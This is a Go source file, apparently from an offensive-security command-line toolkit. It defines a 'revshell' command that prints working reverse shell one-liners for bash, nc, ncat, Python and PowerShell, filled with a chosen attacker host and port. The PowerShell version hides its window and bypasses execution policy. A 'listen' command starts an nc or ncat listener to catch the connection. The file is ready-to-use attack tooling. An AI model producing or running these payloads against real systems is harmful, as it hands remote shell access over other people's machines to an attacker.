package main

import (
	"fmt"
	"strings"
)

func cmdRevshell(args []string) {
	if len(args) < 2 {
		warn("usage: revshell <lhost> <lport> [bash|python|nc|ncat|powershell]")
		return
	}
	lhost, lport := args[0], args[1]
	kind := "bash"
	if len(args) >= 3 {
		kind = strings.ToLower(args[2])
	}

	fmt.Printf("%sReverse shell payloads (LHOST=%s LPORT=%s):%s\n\n", cBold, lhost, lport, cReset)
	switch kind {
	case "bash":
		fmt.Printf("bash -i >& /dev/tcp/%s/%s 0>&1\n", lhost, lport)
	case "nc":
		fmt.Printf("nc -e /bin/sh %s %s\n", lhost, lport)
	case "ncat":
		fmt.Printf("ncat --exec /bin/sh %s %s\n", lhost, lport)
	case "python":
		fmt.Printf("python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"%s\",%s));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/sh\",\"-i\"])'\n", lhost, lport)
	case "powershell":
		fmt.Printf("powershell -NoP -NonI -W Hidden -Exec Bypass -Command \"$c=New-Object Net.Sockets.TCPClient('%s',%s);$s=$c.GetStream();[byte[]]$b=0..65535|%%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$r2=$r+'PS> ';$sb=[text.encoding]::ASCII.GetBytes($r2);$s.Write($sb,0,$sb.Length);$s.Flush()};$c.Close()\"\n", lhost, lport)
	default:
		warn("unknown type %q (bash|python|nc|ncat|powershell)", kind)
		return
	}
	fmt.Printf("\n%sListener:%s nc -lvnp %s\n", cDim, cReset, lport)
}

func cmdListen(args []string) {
	if len(args) < 1 {
		warn("usage: listen <port>")
		return
	}
	port := args[0]
	var bin string
	switch {
	case installed("nc"):
		bin = "nc"
	case installed("ncat"):
		bin = "ncat"
	default:
		errp("nc/ncat not found; cannot listen.")
		return
	}
	line := fmt.Sprintf("%s -lvnp %s", bin, port)
	fmt.Printf("%s[ listen ]%s %s\n\n", cBold+cGreen, cReset, cDim+line+cReset)
	logLine("$ %s", line)
	_ = runLine(line)
}
